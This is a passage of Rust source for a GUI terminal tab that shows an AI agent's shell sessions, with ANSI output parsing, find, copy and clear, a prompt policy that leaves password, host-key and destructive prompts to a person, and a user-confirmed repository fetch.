// Copyright 2026 Guzino (https://github.com/guzino)
// SPDX-License-Identifier: Apache-2.0

//! Terminal dock tab (#293): the agent's shell sessions, live.
//!
//! One sub-tab per session with its status (running, waiting for input, exited N), the
//! streamed output with ANSI colors, find, copy and clear, and an input row for answering
//! a prompt. Input typed here goes to the host and is never logged or kept: the host's
//! transcript shows `[input provided by user]` in its place.

use crate::chat::palette;
use crate::shell;
use crate::theme::Tokens;
use crate::widgets::{self, ButtonVariant, TextInputOptions};
use eframe::egui::{
    self, text::LayoutJob, Align, Color32, CursorIcon, FontId, Layout, RichText, Sense, TextFormat,
    Ui, Vec2,
};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

/// Session list refresh while the tab shows; the rail dot needs it while hidden too.
const LIST_VISIBLE: Duration = Duration::from_millis(1000);
const LIST_HIDDEN: Duration = Duration::from_millis(2500);
/// List polls that must fail in a row before the tabs are cleared: one blip keeps them.
const LIST_FAILURES_TO_CLEAR: u32 = 3;
/// Closed terminal tabs per project, next to `settings.json`.
pub const CLOSED_FILE_NAME: &str = "terminal-closed.json";
/// Output refresh for the selected running session.
const DETAIL: Duration = Duration::from_millis(400);
/// Output kept per session in the view.
const MAX_VIEW_CHARS: usize = 400_000;
/// A line longer than this (output with no newline) continues on the next row, so it
/// can be laid out and trimmed like any other.
const MAX_LINE_CHARS: usize = 2_000;

const SURFACE: &str = "/api/host/terminal/sessions";
const HOST: &str = "/terminal/sessions";
const POLICY_SURFACE: &str = "/api/host/terminal/policy";
const POLICY_HOST: &str = "/terminal/policy";

/// The project's prompt policy (#293), as the host reports it and the app keeps it.
pub type PolicyView = crate::settings::TerminalPolicy;

/// Phrases typed in the policy field, split at commas and new lines.
pub fn parse_phrases(text: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for p in text.split([',', '\n']) {
        let p = p.trim().to_lowercase();
        if !p.is_empty() && !out.contains(&p) {
            out.push(p);
        }
    }
    out
}

/// The prompt-policy panel: closed until asked for, a draft while it is edited.
#[derive(Debug, Default)]
pub struct PolicyPanel {
    pub open: bool,
    /// What the host has, once loaded.
    pub saved: Option<PolicyView>,
    pub draft_all: bool,
    pub draft_phrases: String,
    pub message: Option<(String, bool)>,
    inflight: bool,
    slot: Slot<(PolicyOp, Result<PolicyView, String>)>,
}

/// What a policy request was for.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PolicyOp {
    /// The panel opened.
    Load,
    /// A person saved it.
    Save,
    /// The host has none set (it restarted): the app's copy goes back.
    Restore,
}

#[derive(Debug, Clone, Default, Deserialize, PartialEq)]
pub struct SessionSummary {
    pub id: String,
    #[serde(default)]
    pub command: String,
    #[serde(default)]
    pub cwd: String,
    #[serde(default)]
    pub started_unix_ms: u64,
    #[serde(default)]
    pub running: bool,
    #[serde(default)]
    pub exit_code: Option<i64>,
    #[serde(default)]
    pub timed_out: bool,
    #[serde(default)]
    pub stopped: bool,
    #[serde(default)]
    pub waiting_for_input: bool,
    #[serde(default)]
    pub prompt: Option<String>,
    /// `secret`, `host_key` or `destructive`: the agent may not answer this prompt.
    #[serde(default)]
    pub needs_human: Option<String>,
}

/// A session's state as its sub-tab and the rail show it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Status {
    Running,
    Waiting,
    /// A prompt only a person may answer.
    NeedsYou,
    Exited(i64),
    Stopped,
    TimedOut,
}

impl SessionSummary {
    pub fn status(&self) -> Status {
        if self.running {
            match (self.waiting_for_input, self.needs_human.is_some()) {
                (true, true) => Status::NeedsYou,
                (true, false) => Status::Waiting,
                _ => Status::Running,
            }
        } else if self.stopped {
            Status::Stopped
        } else if self.timed_out {
            Status::TimedOut
        } else {
            Status::Exited(self.exit_code.unwrap_or(-1))
        }
    }
}

impl Status {
    pub fn label(self) -> String {
        match self {
            Self::Running => "running".into(),
            Self::Waiting => "waiting for input".into(),
            Self::NeedsYou => "needs you".into(),
            Self::Exited(code) => format!("exited {code}"),
            Self::Stopped => "stopped".into(),
            Self::TimedOut => "timed out".into(),
        }
    }

    pub fn color(self) -> Color32 {
        match self {
            Self::Running => palette::GREEN_TEXT,
            Self::Waiting | Self::NeedsYou => palette::AMBER_TEXT,
            Self::Exited(0) => palette::DOT_IDLE,
            Self::Exited(_) | Self::TimedOut => palette::ROSE_TEXT,
            Self::Stopped => palette::TEXT_MUTED,
        }
    }

    fn waiting(self) -> bool {
        matches!(self, Self::Waiting | Self::NeedsYou)
    }
}

#[derive(Debug, Clone, Deserialize, PartialEq)]
pub struct Chunk {
    pub seq: u64,
    /// `stdout`, `stderr` or `input`.
    pub stream: String,
    pub text: String,
}

#[derive(Debug, Clone, Deserialize)]
struct Detail {
    #[serde(flatten)]
    summary: SessionSummary,
    #[serde(default)]
    chunks: Vec<Chunk>,
    #[serde(default)]
    next_seq: u64,
    #[serde(default)]
    truncated: bool,
}

/// One line of output, styled as it arrived.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Line {
    pub spans: Vec<Span>,
}

impl Line {
    pub fn text(&self) -> String {
        self.spans.iter().map(|s| s.text.as_str()).collect()
    }

    fn is_empty(&self) -> bool {
        self.spans.iter().all(|s| s.text.is_empty())
    }
}

/// A stream's escape-sequence state, kept across chunks: a color set in one chunk holds in
/// the next, and a sequence split by a chunk boundary still parses.
#[derive(Debug, Clone, Default)]
struct AnsiState {
    color: Option<Color32>,
    bold: bool,
    /// An escape sequence still being read.
    esc: Option<String>,
    /// A carriage return waits to see whether a newline follows.
    cr: bool,
}

/// The output the view holds for one session, parsed once as it arrives.
#[derive(Debug, Clone, Default)]
pub struct Transcript {
    /// The last line is the one still being written.
    pub lines: Vec<Line>,
    pub next_seq: u64,
    /// Clear hides the lines before this index (the host keeps them).
    pub cleared_from: usize,
    /// Older output was dropped, by the host or the view.
    pub truncated: bool,
    /// Fetched after the session ended: nothing more will come.
    pub complete: bool,
    /// Bumped on every change, for the find-count cache.
    pub rev: u64,
    /// Lines dropped from the front so far.
    pub dropped: usize,
    /// Clears so far: a clear restarts the find count.
    pub clears: u64,
    /// The `started_unix_ms` of the session this was built for: a host restart reuses ids.
    pub started_unix_ms: u64,
    chars: usize,
    /// Characters in the last (open) line.
    open_chars: usize,
    /// stdout, stderr, input.
    states: [AnsiState; 3],
}

/// The base color of a stream: stderr in rose, input muted.
fn stream_color(stream: &str) -> (usize, Color32) {
    match stream {
        "stderr" => (1, palette::ROSE_TEXT),
        "input" => (2, palette::TEXT_MUTED),
        _ => (0, palette::CODE_TEXT),
    }
}

/// Whether `esc` (from its ESC on) is a whole escape sequence.
fn esc_done(esc: &str) -> bool {
    let chars: Vec<char> = esc.chars().collect();
    let Some(&kind) = chars.get(1) else {
        return false;
    };
    let last = *chars.last().unwrap_or(&'\0');
    match kind {
        '[' => chars.len() > 2 && ('@'..='~').contains(&last),
        ']' => last == '\u{7}' || (chars.len() > 3 && esc.ends_with("\u{1b}\\")),
        // Character-set designations take one more character.
        '(' | ')' | '*' | '+' | '-' | '.' | '/' | '#' | '%' => chars.len() >= 3,
        _ => true,
    }
}

/// Applies an SGR sequence's parameters. 256-color and RGB colors (`38;5;n`, `48;2;r;g;b`)
/// and backgrounds are skipped whole.
fn apply_sgr(st: &mut AnsiState, params: &str) {
    let codes: Vec<u32> = params.split(';').map(|s| s.parse().unwrap_or(0)).collect();
    let mut i = 0;
    while i < codes.len() {
        match codes[i] {
            0 => (st.color, st.bold) = (None, false),
            1 => st.bold = true,
            22 => st.bold = false,
            39 => st.color = None,
            38 | 48 => {
                i += match codes.get(i + 1) {
                    Some(5) => 2,
                    Some(2) => 4,
                    _ => 0,
                };
            }
            c => {
                if let Some(col) = ansi_color(c) {
                    st.color = Some(col);
                }
            }
        }
        i += 1;
    }
}

impl Transcript {
    /// Appends a chunk of `stream` output, parsing its escape sequences.
    pub fn push(&mut self, stream: &str, text: &str) {
        let (idx, base) = stream_color(stream);
        if self.lines.is_empty() {
            self.lines.push(Line::default());
        }
        for c in text.chars() {
            let st = &mut self.states[idx];
            if let Some(esc) = st.esc.as_mut() {
                esc.push(c);
                if esc_done(esc) {
                    let esc = st.esc.take().unwrap_or_default();
                    if let Some(params) = esc
                        .strip_prefix("\u{1b}[")
                        .and_then(|e| e.strip_suffix('m'))
                    {
                        apply_sgr(st, params);
                    }
                } else if esc.len() > 64 {
                    st.esc = None;
                }
                continue;
            }
            if std::mem::take(&mut st.cr) && c != '\n' {
                // A lone carriage return rewrites the line (a progress bar).
                if let Some(line) = self.lines.last_mut() {
                    self.chars -= line.spans.iter().map(|s| s.text.len()).sum::<usize>();
                    line.spans.clear();
                    self.open_chars = 0;
                }
            }
            let st = &mut self.states[idx];
            match c {
                '\u{1b}' => st.esc = Some(c.to_string()),
                '\r' => st.cr = true,
                '\n' => {
                    self.lines.push(Line::default());
                    self.open_chars = 0;
                }
                c if c.is_control() && c != '\t' => {}
                c => {
                    let (color, bold) = (st.color.unwrap_or(base), st.bold);
                    if self.open_chars >= MAX_LINE_CHARS {
                        self.lines.push(Line::default());
                        self.open_chars = 0;
                    }
                    self.open_chars += 1;
                    let line = self.lines.last_mut().expect("a line");
                    match line.spans.last_mut() {
                        Some(span) if span.color == color && span.bold == bold => {
                            span.text.push(c);
                        }
                        _ => line.spans.push(Span {
                            text: c.to_string(),
                            color,
                            bold,
                        }),
                    }
                    self.chars += c.len_utf8();
                }
            }
        }
        if self.chars > MAX_VIEW_CHARS {
            let mut drop = 0;
            while self.chars > MAX_VIEW_CHARS && drop + 1 < self.lines.len() {
                self.chars -= self.lines[drop]
                    .spans
                    .iter()
                    .map(|s| s.text.len())
                    .sum::<usize>();
                drop += 1;
            }
            if drop > 0 {
                self.lines.drain(..drop);
                self.cleared_from = self.cleared_from.saturating_sub(drop);
                self.dropped += drop;
                self.truncated = true;
            }
        }
        self.rev += 1;
    }

    /// Adds a fetch's chunks (those from `next_seq` on).
    fn merge(&mut self, detail: Detail) {
        if detail.truncated {
            self.truncated = true;
        }
        for chunk in detail.chunks {
            if chunk.seq >= self.next_seq {
                self.push(&chunk.stream, &chunk.text);
                self.next_seq = chunk.seq + 1;
            }
        }
        self.next_seq = self.next_seq.max(detail.next_seq);
        if !detail.summary.running {
            self.complete = true;
        }
    }

    /// Hides what is shown so far; new output shows below.
    pub fn clear_view(&mut self) {
        if self.lines.last().is_some_and(|l| !l.is_empty()) {
            self.lines.push(Line::default());
        }
        self.cleared_from = self.lines.len().saturating_sub(1);
        self.open_chars = 0;
        self.clears += 1;
        self.rev += 1;
    }

    /// The shown lines, without the empty line a trailing newline leaves.
    pub fn visible(&self) -> &[Line] {
        let from = self.cleared_from.min(self.lines.len());
        let mut to = self.lines.len();
        if to > from && self.lines[to - 1].is_empty() {
            to -= 1;
        }
        &self.lines[from..to]
    }

    /// The shown output as plain text, for copy.
    pub fn plain_text(&self) -> String {
        self.visible()
            .iter()
            .map(Line::text)
            .collect::<Vec<_>>()
            .join("\n")
    }

    /// Find matches in the shown lines, counted from scratch (the view counts as output
    /// arrives with `update_find_count`).
    #[cfg(test)]
    pub fn count_matches(&self, find: &str) -> usize {
        self.visible()
            .iter()
            .map(|l| find_ranges(&l.text(), find).len())
            .sum()
    }

    /// Brings `count` up to date. Lines before the open one never change, so only new
    /// lines and the open line are searched; a new find, a clear or a trim starts over.
    fn update_find_count(&self, session: &str, find: &str, count: &mut FindCount) {
        if count.session != session || count.find != find || count.clears != self.clears {
            *count = FindCount {
                session: session.to_string(),
                find: find.to_string(),
                clears: self.clears,
                ..FindCount::default()
            };
        }
        if count.rev == Some(self.rev) {
            return;
        }
        let matches = |l: &Line| {
            if find.is_empty() {
                0
            } else {
                find_ranges(&l.text(), find).len()
            }
        };
        // Line indices here count from the first line ever, so a trim shifts nothing.
        let start = self.dropped + self.cleared_from;
        let open = self.dropped + self.lines.len().saturating_sub(1);
        if count.counts.is_empty() {
            count.first = start;
        }
        // A trim (or the clear point) drops counted lines from the front.
        while count.first < start {
            match count.counts.pop_front() {
                Some(n) => count.settled -= n,
                None => {
                    count.first = start;
                    break;
                }
            }
            count.first += 1;
        }
        for abs in count.first + count.counts.len()..open {
            let n = matches(&self.lines[abs - self.dropped]);
            count.counts.push_back(n);
            count.settled += n;
        }
        let open_line = if open >= start {
            self.lines.get(open - self.dropped).map_or(0, matches)
        } else {
            0
        };
        count.total = count.settled + open_line;
        count.rev = Some(self.rev);
    }
}

/// The find match count of one session's output, kept up to date as output arrives.
#[derive(Debug, Clone, Default)]
struct FindCount {
    session: String,
    find: String,
    clears: u64,
    rev: Option<u64>,
    /// Matches per settled line (every line before the open one), from line `first`
    /// (counted from the first line ever).
    counts: std::collections::VecDeque<usize>,
    first: usize,
    settled: usize,
    total: usize,
}

type Slot<T> = Arc<Mutex<Option<T>>>;

#[derive(Debug, Default)]
pub struct TerminalTabState {
    pub sessions: Vec<SessionSummary>,
    pub selected: Option<String>,
    pub transcripts: HashMap<String, Transcript>,
    /// The answer being typed. Cleared as soon as it is sent.
    pub input: String,
    /// Mask the input (on by itself for a password prompt).
    pub hide_input: bool,
    pub find: String,
    pub find_open: bool,
    pub error: Option<String>,
    /// The sessions, and whether the host has this project's policy set.
    list_slot: Slot<Result<(Vec<SessionSummary>, bool), String>>,
    detail_slot: Slot<(String, Result<Detail, String>)>,
    send_slot: Slot<Result<(), String>>,
    list_inflight: bool,
    detail_inflight: bool,
    listed_at: Option<Instant>,
    detailed_at: Option<Instant>,
    find_count: FindCount,
    /// Finished sessions whose tab was closed, as `(id, started_unix_ms)`: a host restart
    /// reuses ids.
    closed: std::collections::HashSet<(String, u64)>,
    /// Middle-click autoscroll is moving the output: it must not stick to the bottom.
    autoscrolling: bool,
    pub policy: PolicyPanel,
    /// The host's open project: everything here belongs to it.
    project: Option<String>,
    /// The app's saved copy of this project's policy.
    stored: Option<PolicyView>,
    /// A policy a person just saved, for the app to keep: `(project id, policy)`.
    saved_out: Option<(String, PolicyView)>,
    /// The host refused the app's copy: no more restores until a person saves.
    restore_refused: bool,
    /// Height the answer area under the output took last frame, so the output leaves it
    /// room (0 until it is first drawn).
    answer_h: f32,
    /// List polls failed in a row since the last good one.
    list_failures: u32,
    /// The last output-fetch error posted to the bottom bar (posted once until a fetch works).
    detail_error: Option<String>,
    /// Where closed tabs are kept across restarts (`terminal-closed.json`), if anywhere.
    closed_store: Option<std::path::PathBuf>,
    /// Fetch (#1031) is offered: the project came from a repository URL.
    fetch_offered: bool,
    /// The URL petard-host recorded as the project's origin (the one it was cloned from
    /// here, or one the person typed before); `None` when it has none.
    fetch_origin: Option<String>,
    /// The confirmation under the button row is open.
    fetch_confirm: bool,
    /// The URL the person types when petard-host has no record. Never filled in for them:
    /// the project's own record is the agent's to write.
    fetch_typed: String,
    fetch_slot: Slot<Result<String, String>>,
    fetch_inflight: bool,
    /// The last Fetch's outcome: `(text, failed)`.
    fetch_message: Option<(String, bool)>,
}

/// `terminal-closed.json`: each project's closed tabs as `(session id, started_unix_ms)`.
#[derive(Debug, Default, Serialize, Deserialize)]
struct ClosedFile {
    #[serde(default)]
    projects: std::collections::BTreeMap<String, Vec<(String, u64)>>,
}

fn read_closed_file(path: &std::path::Path) -> ClosedFile {
    std::fs::read_to_string(path)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default()
}

/// Rewrites `project`'s entry in the closed-tabs file (removed when empty), through a
/// temporary file and a rename so a crash never leaves it half written.
fn write_closed_file(
    path: &std::path::Path,
    project: &str,
    closed: &std::collections::HashSet<(String, u64)>,
) -> std::io::Result<()> {
    let mut file = read_closed_file(path);
    if closed.is_empty() {
        file.projects.remove(project);
    } else {
        let mut list: Vec<(String, u64)> = closed.iter().cloned().collect();
        list.sort();
        file.projects.insert(project.to_string(), list);
    }
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let tmp = path.with_extension("json.tmp");
    let text = serde_json::to_string_pretty(&file).map_err(std::io::Error::other)?;
    std::fs::write(&tmp, text)?;
    std::fs::rename(&tmp, path).inspect_err(|_| {
        let _ = std::fs::remove_file(&tmp);
    })
}

fn spawn<T: Send + 'static>(
    ctx: &egui::Context,
    slot: &Slot<T>,
    work: impl FnOnce() -> T + Send + 'static,
) {
    let slot = Arc::clone(slot);
    let ctx = ctx.clone();
    std::thread::Builder::new()
        .name("petard-terminal".into())
        .spawn(move || {
            let out = work();
            if let Ok(mut g) = slot.lock() {
                *g = Some(out);
            }
            ctx.request_repaint();
        })
        .ok();
}

fn get(path_tail: &str) -> Result<Value, String> {
    let v = crate::transport::get_host_json(
        &format!("{SURFACE}{path_tail}"),
        &format!("{HOST}{path_tail}"),
    )?;
    if v.get("ok").and_then(Value::as_bool) == Some(false) {
        return Err(v
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("the host refused")
            .to_string());
    }
    Ok(v)
}

/// `GET /terminal/policy`, or `POST` with `body`.
fn policy_request(body: Option<Value>) -> Result<PolicyView, String> {
    let (code, v) = match body {
        Some(body) => crate::transport::post_host_json(POLICY_SURFACE, POLICY_HOST, body)?,
        None => (
            200,
            crate::transport::get_host_json(POLICY_SURFACE, POLICY_HOST)?,
        ),
    };
    if !(200..300).contains(&code) || v.get("ok").and_then(Value::as_bool) == Some(false) {
        return Err(v
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("the host refused")
            .to_string());
    }
    serde_json::from_value(v).map_err(|e| e.to_string())
}

/// Room for the answer row's Enter and Send buttons beside the input.
const ANSWER_BUTTONS_W: f32 = 120.0;
/// Space kept under the answer area, so its last row never meets the panel's edge.
const ANSWER_BOTTOM_PAD: f32 = 10.0;

/// Space between the policy window's groups, and around the Fetch confirmation.
const POLICY_GAP: f32 = 12.0;
/// The prompt-policy window's id salt and title.
const POLICY_MODAL: &str = "terminal_policy";
pub const POLICY_TITLE: &str = "Terminal prompt policy";
/// The Terminal header's settings gear, which opens the prompt-policy window.
pub const SETTINGS_LABEL: &str = "Terminal settings";

/// Width of the prompt-policy window.
const POLICY_W: f32 = 440.0;

/// The prompt-policy window (#293): which prompts the agent must leave to a person. Opened
/// from the Terminal header's settings gear; it moves by its header, keeps where it was
/// moved for the session, and closes with its X or Esc.
fn policy_window(ctx: &egui::Context, t: &Tokens, state: &mut TerminalTabState) {
    if !state.policy.open {
        return;
    }
    let modal = widgets::themed_modal(ctx, t, POLICY_MODAL, POLICY_TITLE, POLICY_W, |ui| {
        ui.label(
            RichText::new(
                "Passwords, host keys and destructive confirmations always need you. \
                 Add more for this project.",
            )
            .size(11.5)
            .color(t.muted),
        );
        ui.add_space(POLICY_GAP);
        let loaded = state.policy.saved.is_some();
        ui.add_enabled_ui(loaded, |ui| {
            widgets::themed_checkbox(ui, t, &mut state.policy.draft_all, "Every prompt needs you")
                .on_hover_text("The agent answers no prompt in this project");
            ui.add_space(POLICY_GAP);
            ui.label(
                RichText::new("Also when a prompt mentions (comma-separated)")
                    .size(11.5)
                    .color(t.muted),
            );
            ui.add_space(2.0);
            let w = ui.available_width();
            widgets::themed_text_input(
                ui,
                t,
                "terminal_policy_phrases",
                &mut state.policy.draft_phrases,
                widgets::TextInputOptions::new("publish, migrate, deploy", w),
            );
        });
        ui.add_space(POLICY_GAP);
        ui.horizontal(|ui| {
            let changed = state.policy.saved.as_ref().is_some_and(|s| {
                s.all_prompts != state.policy.draft_all
                    || s.phrases != parse_phrases(&state.policy.draft_phrases)
            });
            if widgets::themed_secondary_button(ui, t, "Save", changed && !state.policy.inflight)
                .clicked()
            {
                state.save_policy(ctx);
            }
            if state.policy.inflight {
                ui.label(RichText::new("Working\u{2026}").size(11.5).color(t.muted));
            } else if let Some((msg, err)) = &state.policy.message {
                let color = if *err { palette::ROSE_TEXT } else { t.muted };
                ui.label(RichText::new(msg).size(11.5).color(color));
            }
        });
    });
    if modal.close {
        state.policy.open = false;
    }
}

/// A Fetch can take minutes: petard-host stops its own after 15.
const FETCH_TIMEOUT: Duration = Duration::from_secs(16 * 60);

/// Signed `POST /projects/:id/fetch` with the URL the person confirmed; `record` when they
/// typed it because petard-host had none.
fn fetch_request(project: &str, url: &str, record: bool) -> Result<String, String> {
    let _held = crate::endpoints::hold();
    let endpoints = crate::endpoints::current();
    let host_path = format!("/projects/{project}/fetch");
    let target = endpoints
        .host(&host_path)
        .unwrap_or_else(|| endpoints.surface(&format!("/api/projects/{project}/fetch")));
    let sent = crate::human_key::send_json(
        ureq::post(&target).timeout(FETCH_TIMEOUT),
        &if record {
            json!({ "url": url, "record": true })
        } else {
            json!({ "url": url })
        },
    );
    let (code, v) = match sent {
        Ok(resp) => (
            resp.status(),
            resp.into_json::<Value>().unwrap_or(Value::Null),
        ),
        Err(ureq::Error::Status(code, resp)) => {
            (code, resp.into_json::<Value>().unwrap_or(Value::Null))
        }
        Err(e) => return Err(format!("Fetch failed: could not reach the sandbox ({e})")),
    };
    fetch_summary(code, &v)
}

/// The line under the Fetch button for petard-host's answer.
fn fetch_summary(code: u16, v: &Value) -> Result<String, String> {
    if !(200..300).contains(&code) || v.get("ok").and_then(Value::as_bool) != Some(true) {
        let why = v
            .get("error")
            .and_then(Value::as_str)
            .filter(|e| !e.contains("github_pat_"))
            .map(str::to_string)
            .unwrap_or_else(|| format!("HTTP {code}"));
        return Err(format!("Fetch failed: {why}"));
    }
    let count = |k: &str| v.get(k).and_then(Value::as_array).map_or(0, Vec::len);
    let branches = v.get("branches").and_then(Value::as_u64).unwrap_or(0);
    let (updated, removed) = (count("updated"), count("removed"));
    let mut text = format!(
        "Fetched {branches} branch{}: ",
        if branches == 1 { "" } else { "es" }
    );
    if updated == 0 && removed == 0 {
        text.push_str("origin/* is up to date");
    } else {
        text.push_str(&format!("{updated} updated"));
        if removed > 0 {
            text.push_str(&format!(", {removed} removed"));
        }
        text.push_str(" in origin/*");
    }
    Ok(text)
}

/// Fetch, beside Policy: opens the confirmation that shows the URL before anything is sent.
fn fetch_button(ui: &mut Ui, t: &Tokens, state: &mut TerminalTabState) {
    if !state.fetch_offered {
        return;
    }
    let label = if state.fetch_inflight {
        "Fetching\u{2026}"
    } else {
        "Fetch"
    };
    if widgets::themed_ghost_button(ui, t, label, !state.fetch_inflight)
        .on_hover_text("Update origin/* from the project's repository, with your GitHub read token")
        .clicked()
    {
        state.fetch_confirm = !state.fetch_confirm;
        if state.fetch_confirm {
            state.policy.open = false;
            state.fetch_message = None;
        }
    }
}

/// The URL the confirmation sends: the recorded origin, or what the person typed.
fn typed_url(typed: &str) -> Option<&str> {
    let url = typed.trim();
    (url.starts_with("https://")
        && url.len() > "https://".len()
        && !url.contains(char::is_whitespace))
    .then_some(url)
}

/// Fetch's confirmation (#1031): the full URL, then the person's Fetch or Cancel. With no
/// recorded origin, the person types the URL; nothing the agent wrote is offered.
fn fetch_confirm_panel(ui: &mut Ui, t: &Tokens, state: &mut TerminalTabState) {
    if !state.fetch_confirm || !state.fetch_offered {
        return;
    }
    let ctx = ui.ctx().clone();
    ui.add_space(POLICY_GAP);
    egui::Frame::NONE
        .fill(palette::INSET_BG)
        .corner_radius(palette::R_CTRL)
        .inner_margin(egui::Margin::symmetric(14, 12))
        .show(ui, |ui| {
            ui.set_width(ui.available_width());
            ui.spacing_mut().item_spacing.y = 4.0;
            let url = match state.fetch_origin.clone() {
                Some(origin) => {
                    ui.label(RichText::new("Fetch from").size(11.5).color(t.muted));
                    ui.add(
                        egui::Label::new(
                            RichText::new(&origin).monospace().size(12.0).color(t.ink),
                        )
                        .wrap(),
                    );
                    Some(origin)
                }
                None => {
                    ui.label(
                        RichText::new(
                            "Petard has no record of where this project came from. Type the \
                             repository URL to fetch from; it becomes this project's origin \
                             for Fetch.",
                        )
                        .size(11.5)
                        .color(t.muted),
                    );
                    ui.add_space(2.0);
                    let w = ui.available_width();
                    widgets::themed_text_input(
                        ui,
                        t,
                        "terminal_fetch_url",
                        &mut state.fetch_typed,
                        widgets::TextInputOptions::new("https://github.com/owner/repo", w)
                            .monospace(true),
                    );
                    typed_url(&state.fetch_typed).map(str::to_string)
                }
            };
            ui.add_space(2.0);
            ui.label(
                RichText::new(
                    "Uses your GitHub read token for a github.com URL. Updates origin/* only; \
                     your branches, HEAD and files are not touched.",
                )
                .size(11.5)
                .color(t.muted),
            );
            ui.add_space(POLICY_GAP);
            ui.horizontal(|ui| {
                let record = state.fetch_origin.is_none();
                if widgets::themed_primary_button(ui, t, "Fetch", url.is_some()).clicked() {
                    if let Some(url) = &url {
                        state.start_fetch(&ctx, url, record);
                    }
                }
                if widgets::themed_secondary_button(ui, t, "Cancel", true).clicked() {
                    state.fetch_confirm = false;
                }
            });
        });
}

/// The last Fetch's outcome, under the button row.
fn fetch_line(ui: &mut Ui, t: &Tokens, state: &TerminalTabState) {
    if let Some((text, failed)) = &state.fetch_message {
        let color = if *failed { palette::ROSE_TEXT } else { t.muted };
        ui.add_space(4.0);
        ui.label(RichText::new(text).size(11.5).color(color));
    }
}

fn post(path_tail: &str, body: Value) -> Result<(), String> {
    let (code, v) = crate::transport::post_host_json(
        &format!("{SURFACE}{path_tail}"),
        &format!("{HOST}{path_tail}"),
        body,
    )?;
    if (200..300).contains(&code) {
        Ok(())
    } else {
        Err(v
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("the host refused")
            .to_string())
    }
}

impl TerminalTabState {
    /// Takes finished fetches and asks again: the list always (the rail dot), the selected
    /// session's output while the tab shows.
    pub fn poll(&mut self, ctx: &egui::Context, visible: bool) {
        self.poll_policy();
        self.poll_fetch();
        if let Some(res) = self.list_slot.lock().ok().and_then(|mut g| g.take()) {
            self.list_inflight = false;
            match res {
                Ok((list, policy_set)) => {
                    self.list_failures = 0;
                    self.apply_list(list);
                    self.error = None;
                    if self.wants_restore(policy_set) {
                        self.restore_policy(ctx);
                    }
                }
                Err(e) => {
                    // One failed poll keeps the tabs and the selection; a host that stays
                    // unreachable (or no project) clears them.
                    self.list_failures += 1;
                    if self.list_failures >= LIST_FAILURES_TO_CLEAR {
                        self.sessions.clear();
                    }
                    self.error = Some(e);
                }
            }
        }
        if let Some((id, res)) = self.detail_slot.lock().ok().and_then(|mut g| g.take()) {
            self.detail_inflight = false;
            match res {
                Ok(detail) => {
                    self.detail_error = None;
                    self.apply_detail(&id, detail);
                }
                Err(e) => {
                    // The tab's own error line only shows with no sessions: say it in the
                    // bottom bar, once until a fetch works again.
                    if self.detail_error.as_deref() != Some(e.as_str()) {
                        crate::activity::error(ctx, detail_failure(&e));
                        self.detail_error = Some(e);
                    }
                }
            }
        }
        // A failed send or stop is an action's result: the bottom bar shows it, even while a
        // session is open (the tab's own error line only shows with no sessions).
        if let Some(Err(e)) = self.send_slot.lock().ok().and_then(|mut g| g.take()) {
            crate::activity::error(ctx, send_failure(&e));
        }

        let list_every = if visible { LIST_VISIBLE } else { LIST_HIDDEN };
        if !self.list_inflight && self.listed_at.is_none_or(|t| t.elapsed() >= list_every) {
            self.list_inflight = true;
            self.listed_at = Some(Instant::now());
            spawn(ctx, &self.list_slot, || {
                get("").and_then(|v| {
                    let sessions =
                        serde_json::from_value(v.get("sessions").cloned().unwrap_or(json!([])))
                            .map_err(|e| e.to_string())?;
                    // An older host without the flag has no policy route either.
                    let set = v.get("policy_set").and_then(Value::as_bool).unwrap_or(true);
                    Ok((sessions, set))
                })
            });
        }
        ctx.request_repaint_after(list_every);
        if visible && self.selected.is_some() {
            ctx.request_repaint_after(DETAIL);
        }

        let Some((id, since)) = self.detail_due(visible) else {
            return;
        };
        self.detail_inflight = true;
        self.detailed_at = Some(Instant::now());
        spawn(ctx, &self.detail_slot, move || {
            let res = get(&format!("/{id}?since={since}"))
                .and_then(|v| serde_json::from_value::<Detail>(v).map_err(|e| e.to_string()));
            (id, res)
        });
    }

    /// Takes the host's session list: closed tabs stay closed, and a transcript built for
    /// an earlier session with the same id (a host restart reuses ids) is dropped.
    fn apply_list(&mut self, list: Vec<SessionSummary>) {
        // Forget closes for sessions the host no longer keeps, so the store stays small. An
        // empty list (a host restart, or a project that is still opening) prunes nothing: a
        // close is keyed by id and start time, so keeping it can never hide a new session.
        let before = self.closed.len();
        if !list.is_empty() {
            self.closed.retain(|(id, started)| {
                list.iter()
                    .any(|s| &s.id == id && s.started_unix_ms == *started)
            });
        }
        if self.closed.len() != before {
            self.save_closed();
        }
        self.sessions = list;
        self.sessions
            .retain(|s| !self.closed.contains(&(s.id.clone(), s.started_unix_ms)));
        let sessions = &self.sessions;
        self.transcripts.retain(|id, t| {
            sessions
                .iter()
                .any(|s| &s.id == id && s.started_unix_ms == t.started_unix_ms)
        });
        self.reselect();
    }

    /// Merges a fetched detail into its session's transcript. A detail for a session that
    /// is no longer listed (closed while the fetch ran) or for an earlier session with the
    /// same id is dropped.
    fn apply_detail(&mut self, id: &str, detail: Detail) {
        let Some(s) = self
            .sessions
            .iter_mut()
            .find(|s| s.id == id && s.started_unix_ms == detail.summary.started_unix_ms)
        else {
            return;
        };
        *s = detail.summary.clone();
        let started = s.started_unix_ms;
        self.transcript_for(id, started).merge(detail);
    }

    /// The transcript for session `id` started at `started`, new if the one kept was built
    /// for an earlier session with that id.
    fn transcript_for(&mut self, id: &str, started: u64) -> &mut Transcript {
        let t = self.transcripts.entry(id.to_string()).or_default();
        if t.started_unix_ms != started {
            *t = Transcript {
                started_unix_ms: started,
                ..Transcript::default()
            };
        }
        t
    }

    /// The selected session's output is due a fetch: the tab shows, the session can still
    /// change, and the last fetch is [`DETAIL`] old. Returns `(id, since)`.
    fn detail_due(&self, visible: bool) -> Option<(String, u64)> {
        if !visible || self.detail_inflight {
            return None;
        }
        let id = self.selected.clone()?;
        let transcript = self.transcripts.get(&id);
